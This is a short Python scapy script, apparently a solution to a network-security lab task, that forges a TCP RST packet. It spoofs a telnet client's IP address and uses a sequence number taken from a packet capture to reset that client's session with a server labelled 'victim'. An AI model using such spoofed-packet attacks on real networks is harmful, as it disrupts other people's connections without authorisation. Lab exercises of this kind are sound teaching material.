#!/usr/bin/env python3
"""任务 2:手工构造 TCP RST 报文
参数取自抓包:客户端端口、客户端下一个序列号(Next sequence number)。
注意:src 必须与发起 telnet 的客户端一致,否则服务器不会接受该 RST。
"""

from scapy.all import IP, TCP, send, ls

SERVER = "10.9.0.5"      # victim
CLIENT = "10.9.0.7"      # telnet 客户端(user2)
SPORT = 45250            # 抓包得到的客户端端口
SEQ = 923696642          # 抓包得到的 next sequence number

ip = IP(src=CLIENT, dst=SERVER)
tcp = TCP(sport=SPORT, dport=23, flags="R", seq=SEQ)
pkt = ip / tcp

ls(pkt)
send(pkt, verbose=0)
